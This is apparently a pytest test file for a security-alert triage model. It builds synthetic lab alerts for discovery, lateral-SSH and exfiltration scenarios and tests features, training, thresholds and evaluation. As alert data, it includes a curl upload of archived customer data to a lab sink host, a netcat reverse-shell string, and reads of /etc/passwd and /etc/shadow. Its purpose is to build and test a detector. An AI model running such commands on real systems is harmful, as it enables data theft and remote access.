"""Tests for Layer 1 triage (R4): features, training, threshold, LOSO, baseline, speed.

The labeled runs are built here from plain Alert objects (no dependency on the
synthetic generator or the labeler), shaped like the real range: snoopy command
alerts, sshd logins, nginx access alerts, cron jobs and file-integrity alerts on
web-01 / db-01 / ws-01. Ten minutes of benign noise per run, plus one attack burst.
"""

from __future__ import annotations

import itertools
import time
from collections.abc import Callable
from datetime import datetime, timedelta, timezone

import joblib
import pytest

from soc_copilot.models import Alert, AlertLabel, TriagedAlert
from soc_copilot.triage import (
    FeatureExtractor,
    RuleBaselineTriage,
    TriageModel,
    alert_tokens,
    build_pipeline,
    choose_threshold,
    evaluate_triage,
    leave_one_scenario_out,
    run_features,
    tokenize,
    train,
)
from soc_copilot.triage.features import BURST_CAP, MAX_RULE_LEVEL, MAX_TOKENS_PER_FIELD
from soc_copilot.triage.model import MAX_THRESHOLD

T0 = datetime(2026, 11, 22, 10, 0, tzinfo=timezone.utc)
HOSTS = {"web-01": "10.10.0.11", "db-01": "10.10.0.12", "ws-01": "10.10.0.13", "sink-01": "10.10.0.99"}
SCENARIOS = ["s1-discovery", "s2-lateral-ssh", "s3-collect-exfil"]


# ------------------------------------------------------------------ alert makers


def snoopy(aid, t, host, command, *, user="root", rule_id="100200", level=6,
           mitre=("T1082",), groups=("snoopy", "linux_command", "discovery")) -> Alert:
    """A command alert decoded by our snoopy decoder (default: the discovery rule)."""
    uid = "0" if user == "root" else "1000"
    exe = command.split()[0].rsplit("/", 1)[-1]
    return Alert(
        id=aid, ts=T0 + timedelta(seconds=t), host=host, rule_id=rule_id, rule_level=level,
        rule_description="Linux command executed", rule_groups=list(groups),
        mitre_ids=list(mitre), decoder="snoopy", location="/var/log/syslog",
        user=user, command=command,
        extra={"uid": uid, "sid": "812", "ppid": "811", "tty": "(none)", "cwd": "/root"},
        full_log=(f"snoopy[4242]: user={user} uid={uid} sid=812 ppid=811 tty=(none) "
                  f"cwd=/root filename=/usr/bin/{exe}: {command}"),
    )


def sshd_login(aid, t, host, src_ip, user="root") -> Alert:
    """sshd authentication success (Wazuh rule 5715)."""
    return Alert(
        id=aid, ts=T0 + timedelta(seconds=t), host=host, rule_id="5715", rule_level=3,
        rule_description="sshd: authentication success.",
        rule_groups=["syslog", "sshd", "authentication_success"], mitre_ids=["T1078", "T1021"],
        decoder="sshd", location="/var/log/auth.log", src_ip=src_ip, user=user,
        full_log=f"sshd[999]: Accepted publickey for {user} from {src_ip} port 51234 ssh2",
    )


def web_access(aid, t, url="/missing.png", src_ip=HOSTS["ws-01"]) -> Alert:
    """nginx access-log alert on web-01 (a 404 while alice browses)."""
    return Alert(
        id=aid, ts=T0 + timedelta(seconds=t), host="web-01", rule_id="31101", rule_level=5,
        rule_description="Web server 400 error code.", rule_groups=["web", "accesslog"],
        decoder="web-accesslog", location="/var/log/nginx/access.log",
        src_ip=src_ip, url=url, user_agent="Mozilla/5.0",
        full_log=f'{src_ip} - - [22/Nov/2026:10:00:00 +0000] "GET {url} HTTP/1.1" 404 153 "-" "Mozilla/5.0"',
    )


def file_added(aid, t, host, path) -> Alert:
    """File integrity monitoring: file added (Wazuh rule 554)."""
    return Alert(
        id=aid, ts=T0 + timedelta(seconds=t), host=host, rule_id="554", rule_level=5,
        rule_description="File added to the system.",
        rule_groups=["ossec", "syscheck", "syscheck_entry_added", "syscheck_file"],
        decoder="syscheck_new_entry", location="syscheck", file_path=path,
        full_log=f"File '{path}' added",
    )


def plain(aid, level, mitre=()) -> Alert:
    """A bare alert, for the rule baseline."""
    return Alert(id=aid, ts=T0, host="web-01", rule_id="1", rule_level=level,
                 rule_description="test", mitre_ids=list(mitre))


# --------------------------------------------------------------- labeled runs


def benign_noise(shift: float, next_id: Callable[[], str]) -> list[Alert]:
    """Ten minutes of normal activity, the same in every scenario."""
    alerts = [web_access(next_id(), t + shift, url=f"/img/{t}.png") for t in range(0, 600, 45)]
    for t in range(30, 600, 120):  # cron jobs on every host
        for host in ("web-01", "db-01", "ws-01"):
            alerts.append(snoopy(next_id(), t + shift, host, "/bin/sh -c run-parts --report /etc/cron.hourly",
                                 rule_id="100100", level=3, mitre=(), groups=("snoopy", "linux_command")))
    for t, cmd in ((60, "ls -la /home/alice/docs"), (150, "python3 report.py"), (500, "vim notes.txt")):
        alerts.append(snoopy(next_id(), t + shift, "ws-01", cmd, user="alice",
                             rule_id="100100", level=3, mitre=(), groups=("snoopy", "linux_command")))
    # Benign look-alikes: alice lists her processes (same rule as attacker discovery),
    # and the nightly backup writes a new file (same FIM rule as the attacker's archive).
    alerts.append(snoopy(next_id(), 420 + shift, "ws-01", "ps aux", user="alice", mitre=("T1057",)))
    alerts.append(file_added(next_id(), 550 + shift, "db-01", "/var/backups/db-dump.sql.gz"))
    return alerts


def attack_steps(scenario: str, t: float, next_id: Callable[[], str]) -> list[Alert]:
    """The attack alerts of one scenario, starting at second ``t``."""
    if scenario == "s1-discovery":  # foothold on web-01 as www-data, discovery burst
        commands = [("whoami", "T1033"), ("id", "T1033"), ("uname -a", "T1082"), ("hostname", "T1082"),
                    ("cat /etc/passwd", "T1087.001"), ("ps -ef", "T1057"), ("ip addr show", "T1016"),
                    ("cat /etc/hosts", "T1018")]
        return [snoopy(next_id(), t + 3 * i, "web-01", cmd, user="www-data", mitre=(m,))
                for i, (cmd, m) in enumerate(commands)]
    if scenario == "s2-lateral-ssh":  # web-01 -> db-01 over SSH, discovery on both
        return [
            snoopy(next_id(), t, "web-01", "whoami", mitre=("T1033",)),
            snoopy(next_id(), t + 3, "web-01", "cat /etc/hosts", mitre=("T1018",)),
            snoopy(next_id(), t + 6, "web-01", "ssh -i /tmp/.k root@10.10.0.12 id", rule_id="100220",
                   level=8, mitre=("T1021.004",), groups=("snoopy", "linux_command", "lateral_movement")),
            sshd_login(next_id(), t + 7, "db-01", HOSTS["web-01"]),
            snoopy(next_id(), t + 8, "db-01", "id", mitre=("T1033",)),
            snoopy(next_id(), t + 11, "db-01", "uname -a", mitre=("T1082",)),
            snoopy(next_id(), t + 14, "db-01", "ls -la /var/lib/postgresql", mitre=("T1083",)),
        ]
    if scenario == "s3-collect-exfil":  # on db-01: find, archive and send the customer data
        return [
            sshd_login(next_id(), t - 3, "db-01", HOSTS["web-01"]),
            snoopy(next_id(), t, "db-01", "find /var/lib/customers -name *.csv", mitre=("T1083",)),
            snoopy(next_id(), t + 4, "db-01", "tar czf /tmp/.c.tgz /var/lib/customers", rule_id="100230",
                   level=8, mitre=("T1560.001",), groups=("snoopy", "linux_command", "collection")),
            file_added(next_id(), t + 5, "db-01", "/tmp/.c.tgz"),
            snoopy(next_id(), t + 9, "db-01", "curl -T /tmp/.c.tgz http://10.10.0.99/upload",
                   rule_id="100240", level=10, mitre=("T1048",),
                   groups=("snoopy", "linux_command", "exfiltration")),
        ]
    raise ValueError(scenario)


def make_run(scenario: str, run: int = 0) -> tuple[str, list[Alert], list[AlertLabel]]:
    """One labeled run (a dataset for train / leave_one_scenario_out)."""
    counter = itertools.count()

    def next_id() -> str:
        return f"{scenario}.r{run}.{next(counter):03d}"

    shift = 7 * run  # runs of the same scenario differ a little in timing
    benign = benign_noise(shift, next_id)
    attack = attack_steps(scenario, 200 + shift, next_id)
    labels = [AlertLabel(alert_id=a.id, label="benign") for a in benign]
    labels += [AlertLabel(alert_id=a.id, label="attack") for a in attack]
    alerts = benign + attack
    if scenario == "s2-lateral-ssh":  # alice logs in to web-01 during the attack: ambiguous
        odd = sshd_login(next_id(), 205 + shift, "web-01", HOSTS["ws-01"], user="alice")
        alerts.append(odd)
        labels.append(AlertLabel(alert_id=odd.id, label="ambiguous"))
    return scenario, alerts, labels


@pytest.fixture(scope="module")
def datasets():
    """Three scenarios; s1 has two runs (LOSO must hold both out together)."""
    return [make_run("s1-discovery", 0), make_run("s1-discovery", 1),
            make_run("s2-lateral-ssh", 0), make_run("s3-collect-exfil", 0)]


@pytest.fixture(scope="module")
def model(datasets):
    return train(datasets, version="test-logreg")


# ---------------------------------------------------------------------- features


def test_tokenize_lowercases_splits_and_drops_numbers():
    assert tokenize("/usr/bin/Whoami --ALL") == ["usr", "bin", "whoami", "all"]
    assert tokenize("nc 10.10.0.99 4444 -e /bin/sh") == ["nc", "e", "bin", "sh"]
    assert tokenize("cat /etc/passwd /etc/shadow") == ["cat", "etc", "passwd", "shadow"]  # deduped
    assert tokenize(None) == [] and tokenize("") == []
    assert len(tokenize(" ".join(f"w{i}" for i in range(500)))) == MAX_TOKENS_PER_FIELD


def test_tokens_come_from_command_and_file_path_only():
    cmd = snoopy("t0", 0, "web-01", "cat /etc/passwd")
    assert alert_tokens(cmd) == ["cmd:cat", "cmd:etc", "cmd:passwd"]
    assert alert_tokens(file_added("t1", 0, "db-01", "/tmp/.c.tgz")) == ["path:tmp", "path:c", "path:tgz"]
    # full_log is not a feature: web logs are mostly IPs, timestamps and user agents.
    web = web_access("t2", 0)
    noisy = web.model_copy(update={"full_log": "whoami cat /etc/passwd 10.10.0.99"})
    assert FeatureExtractor().features(web) == FeatureExtractor().features(noisy)


def test_feature_dict_contents():
    f = FeatureExtractor().features(snoopy("f0", 0, "web-01", "cat /etc/passwd", mitre=("T1087.001",)))
    assert f["rule_id"] == "100200"
    assert f["rule_level"] == pytest.approx(6 / MAX_RULE_LEVEL)
    assert f["rule_groups"] == ["discovery", "linux_command", "snoopy"]
    assert f["decoder"] == "snoopy" and "host" not in f  # no host identity (D19)
    assert f["has_mitre"] == 1 and f["mitre"] == ["T1087.001"]
    assert f["user_is_root"] == 1 and f["has_command"] == 1
    assert f["burst_60s"] == 0 and f["novel_rule_on_host"] == 1

    web = FeatureExtractor().features(web_access("f1", 0))
    assert (web["has_mitre"], web["has_command"], web["user_is_root"], web["tokens"]) == (0, 0, 0, [])
    # root is recognised by the snoopy uid as well as by the user name
    by_uid = plain("f2", 3).model_copy(update={"extra": {"uid": "0"}})
    assert FeatureExtractor().features(by_uid)["user_is_root"] == 1
    assert FeatureExtractor().features(snoopy("f3", 0, "ws-01", "ls", user="alice"))["user_is_root"] == 0


def test_burst_counts_earlier_alerts_of_the_same_host_in_the_last_60s():
    ex = FeatureExtractor()
    bursts = [ex.extract(snoopy(f"b{t}", t, "web-01", "whoami"))["burst_60s"] for t in (0, 10, 20)]
    assert [b * BURST_CAP for b in bursts] == [0, 1, 2]
    assert ex.extract(snoopy("b-db", 25, "db-01", "whoami"))["burst_60s"] == 0  # other host
    assert ex.features(snoopy("b75", 75, "web-01", "id"))["burst_60s"] * BURST_CAP == 1  # only t=20 left
    assert ex.features(snoopy("b90", 90, "web-01", "id"))["burst_60s"] == 0

    flood = FeatureExtractor()
    for i in range(30):
        flood.extract(snoopy(f"fl{i}", i, "web-01", "id"))
    assert flood.features(snoopy("fl-last", 30, "web-01", "id"))["burst_60s"] == 1.0  # capped


def test_novelty_is_per_host_and_rule_and_reset_forgets():
    ex = FeatureExtractor()
    seq = [snoopy("n0", 0, "web-01", "whoami"), snoopy("n1", 1, "web-01", "id"),
           snoopy("n2", 2, "db-01", "whoami"), sshd_login("n3", 3, "web-01", HOSTS["ws-01"])]
    assert [ex.extract(a)["novel_rule_on_host"] for a in seq] == [1, 0, 1, 1]
    ex.reset()
    assert ex.features(seq[1])["novel_rule_on_host"] == 1


def test_features_does_not_change_the_context():
    ex = FeatureExtractor()
    alert = snoopy("c0", 0, "web-01", "whoami")
    assert ex.features(alert) == ex.features(alert)
    ex.extract(alert)
    assert ex.features(alert)["novel_rule_on_host"] == 0


def test_run_features_replays_in_time_order_and_keeps_input_order():
    a0 = snoopy("r0", 0, "web-01", "whoami")
    a1 = snoopy("r1", 5, "web-01", "id")
    a2 = snoopy("r2", 10, "web-01", "uname -a")
    feats = run_features([a2, a0, a1])  # file order is not time order
    assert [f["tokens"][0] for f in feats] == ["cmd:uname", "cmd:whoami", "cmd:id"]
    assert [f["burst_60s"] * BURST_CAP for f in feats] == [2, 0, 1]
    assert [f["novel_rule_on_host"] for f in feats] == [0, 1, 0]


# ---------------------------------------------------------------------- training


def test_train_gives_a_working_model(model, datasets):
    assert isinstance(model, TriageModel)
    assert model.version == "test-logreg"
    assert 0.0 < model.threshold <= MAX_THRESHOLD
    model.reset_context()
    result = model.triage(datasets[0][1][0])
    assert isinstance(result, TriagedAlert)
    assert 0.0 <= result.score <= 1.0
    assert result.kept == (result.score >= model.threshold)
    assert result.model_version == "test-logreg"


def test_default_threshold_keeps_95_percent_of_training_attacks(model, datasets):
    on_training_data = evaluate_triage(model, datasets)
    assert on_training_data["recall"] >= 0.95
    assert on_training_data["n_excluded"] == 1  # the ambiguous alert of s2 is not scored


def test_model_scores_attacks_above_benign(model, datasets):
    attack, benign = [], []
    for _, alerts, labels in datasets:
        label_of = {lab.alert_id: lab.label for lab in labels}
        for alert, score in zip(alerts, model.score_run(alerts)):
            if label_of[alert.id] == "attack":
                attack.append(score)
            elif label_of[alert.id] == "benign":
                benign.append(score)
    assert sum(attack) / len(attack) > sum(benign) / len(benign) + 0.3


def test_score_reads_but_does_not_change_the_context(model):
    model.reset_context()
    alert = snoopy("ctx0", 0, "web-01", "whoami")
    first = model.score(alert)
    assert model.score(alert) == first
    assert model.context.features(alert)["novel_rule_on_host"] == 1
    model.triage(alert)  # the live path records the alert
    assert model.context.features(alert)["novel_rule_on_host"] == 0
    model.reset_context()
    assert model.context.features(alert)["novel_rule_on_host"] == 1


def test_live_triage_matches_offline_replay(model, datasets):
    """Training features (offline replay) and live features must be the same.

    Alerts with the same timestamp keep their file order in both paths (this run has a
    web 404 and a cron job on web-01 at the same second, so the order matters for burst).
    """
    _, alerts, _ = datasets[2]
    offline = dict(zip((a.id for a in alerts), model.score_run(alerts)))
    model.reset_context()
    for alert in sorted(alerts, key=lambda a: a.ts):  # stable sort, like the live stream
        assert model.triage(alert).score == pytest.approx(offline[alert.id], abs=1e-12)


def test_explicit_threshold_and_default_version(datasets):
    m = train(datasets, threshold=0.3)
    assert m.threshold == 0.3
    assert m.version.startswith("logreg-")


def test_train_rejects_bad_input(datasets):
    scenario, alerts, labels = datasets[0]
    only_benign = [AlertLabel(alert_id=lab.alert_id, label="benign") for lab in labels]
    with pytest.raises(ValueError):
        train([(scenario, alerts, only_benign)])
    with pytest.raises(ValueError):
        build_pipeline("svm")


# --------------------------------------------------------------------- threshold


def test_choose_threshold_is_the_highest_that_keeps_the_target_recall():
    labels = [1, 1, 1, 1, 0, 0]
    scores = [0.9, 0.8, 0.7, 0.2, 0.1, 0.3]
    assert choose_threshold(labels, scores, target_recall=0.75, max_threshold=1.0) == 0.7
    assert choose_threshold(labels, scores, target_recall=1.0, max_threshold=1.0) == 0.2


def test_choose_threshold_default_is_95_percent_recall():
    labels = [1] * 20 + [0] * 5
    scores = [i / 40 for i in range(1, 21)] + [0.01] * 5  # attack scores 0.025 .. 0.5
    t = choose_threshold(labels, scores)
    assert t == 2 / 40  # 19 of 20 attack alerts kept, only the lowest one dropped
    assert sum(1 for s, y in zip(scores, labels) if y == 1 and s >= t) / 20 >= 0.95


def test_choose_threshold_is_capped_and_needs_attacks():
    assert choose_threshold([1, 1, 0], [0.99, 0.98, 0.01]) == MAX_THRESHOLD
    with pytest.raises(ValueError):
        choose_threshold([0, 0], [0.1, 0.2])


# ------------------------------------------------------------ leave-one-scenario-out


def test_loso_has_one_fold_per_scenario(datasets):
    result = leave_one_scenario_out(datasets)
    assert result["kind"] == "logreg"
    assert [f["scenario"] for f in result["folds"]] == SCENARIOS
    all_labels = [lab.label for _, _, labels in datasets for lab in labels]
    pooled = result["pooled"]
    assert sum(f["n_test"] for f in result["folds"]) == pooled["n_test"] == len(all_labels) - 1
    assert pooled["n_attack"] == all_labels.count("attack")
    assert pooled["n_excluded"] == all_labels.count("ambiguous") == 1
    for fold in result["folds"]:
        assert {"precision", "recall", "f1", "n_test", "n_attack", "threshold"} <= fold.keys()
        assert all(0.0 <= fold[k] <= 1.0 for k in ("precision", "recall", "f1"))
        assert 0.0 < fold["threshold"] <= MAX_THRESHOLD
    # pooled = micro average: computed once from the summed counts
    assert pooled["recall"] == pytest.approx(pooled["tp"] / (pooled["tp"] + pooled["fn"]))
    assert pooled["precision"] == pytest.approx(pooled["tp"] / (pooled["tp"] + pooled["fp"]))
    # sanity floor on this small, fairly separable data (catches broken feature wiring)
    assert pooled["recall"] >= 0.75 and pooled["f1"] >= 0.6


def test_loso_fold_never_sees_the_held_out_scenario(datasets):
    """A fold = a model trained only on the other scenarios, tested on the held-out runs."""
    fold = leave_one_scenario_out(datasets)["folds"][0]
    assert fold["scenario"] == "s1-discovery"
    model = train([d for d in datasets if d[0] != "s1-discovery"])
    manual = evaluate_triage(model, [d for d in datasets if d[0] == "s1-discovery"])
    assert fold["threshold"] == pytest.approx(model.threshold)
    assert {k: manual[k] for k in ("tp", "fp", "fn", "tn", "n_excluded")} == {
        k: fold[k] for k in ("tp", "fp", "fn", "tn", "n_excluded")}


def test_loso_needs_two_scenarios(datasets):
    with pytest.raises(ValueError):
        leave_one_scenario_out([d for d in datasets if d[0] == "s1-discovery"])


def test_random_forest_variant(datasets):
    rf = train(datasets, kind="rf")
    assert rf.version.startswith("rf-")
    assert 0.0 < rf.threshold <= MAX_THRESHOLD
    assert all(w >= 0 for _, w in rf.top_features(5))  # importances have no sign
    result = leave_one_scenario_out(datasets, kind="rf")
    assert result["kind"] == "rf" and len(result["folds"]) == len(SCENARIOS)


# ------------------------------------------------------- persistence, explainability


def test_save_load_roundtrip(model, datasets, tmp_path):
    path = tmp_path / "models" / "triage.joblib"  # save() creates the folder
    model.save(path)
    loaded = TriageModel.load(path)
    assert (loaded.version, loaded.threshold) == (model.version, model.threshold)
    _, alerts, _ = datasets[3]
    assert loaded.score_run(alerts) == pytest.approx(model.score_run(alerts))
    assert loaded.top_features(10) == model.top_features(10)


def test_load_rejects_other_files(tmp_path):
    path = tmp_path / "other.joblib"
    joblib.dump({"something": "else"}, path)
    with pytest.raises(ValueError):
        TriageModel.load(path)


def test_top_features_are_readable_and_sorted(model):
    top = model.top_features(15)
    assert 0 < len(top) <= 15
    weights = [abs(w) for _, w in top]
    assert weights == sorted(weights, reverse=True)
    assert not any(name.startswith("hash#") for name, _ in top)  # unused columns have weight 0
    names = model.pipeline.named_steps["features"].get_feature_names_out()
    assert any("cmd:whoami" in name.split("|") for name in names)  # hashed words keep their name


# ---------------------------------------------------------------------- baseline


def test_rule_baseline_keeps_high_level_or_mitre():
    base = RuleBaselineTriage()
    assert base.version == "rule-baseline"
    assert base.triage(plain("x1", 7)).kept
    assert base.triage(plain("x2", 3, mitre=("T1082",))).kept
    dropped = base.triage(plain("x3", 6))
    assert not dropped.kept and dropped.score == 0.0 and dropped.model_version == "rule-baseline"
    assert RuleBaselineTriage(min_level=12).score(plain("x4", 10)) == 0.0
    base.reset_context()  # same interface as TriageModel; nothing to reset


def test_rule_baseline_can_be_evaluated_like_a_model(datasets):
    result = evaluate_triage(RuleBaselineTriage(), datasets)
    assert result["n_test"] + result["n_excluded"] == sum(len(a) for _, a, _ in datasets)
    assert all(0.0 <= result[k] <= 1.0 for k in ("precision", "recall", "f1"))


# -------------------------------------------------------------------------- speed


def test_scoring_one_alert_is_fast(model, datasets):
    """R4.4: well under 5 ms per alert on average (typically far below 1 ms)."""
    alerts = [a for _, run_alerts, _ in datasets for a in run_alerts]
    model.reset_context()
    for alert in alerts[:20]:  # warm-up
        model.triage(alert)
    n = 300
    batch = (alerts * (n // len(alerts) + 1))[:n]
    model.reset_context()
    start = time.perf_counter()
    for alert in batch:
        model.triage(alert)
    avg_ms = (time.perf_counter() - start) * 1000 / n
    assert avg_ms < 5.0, f"{avg_ms:.2f} ms per alert"
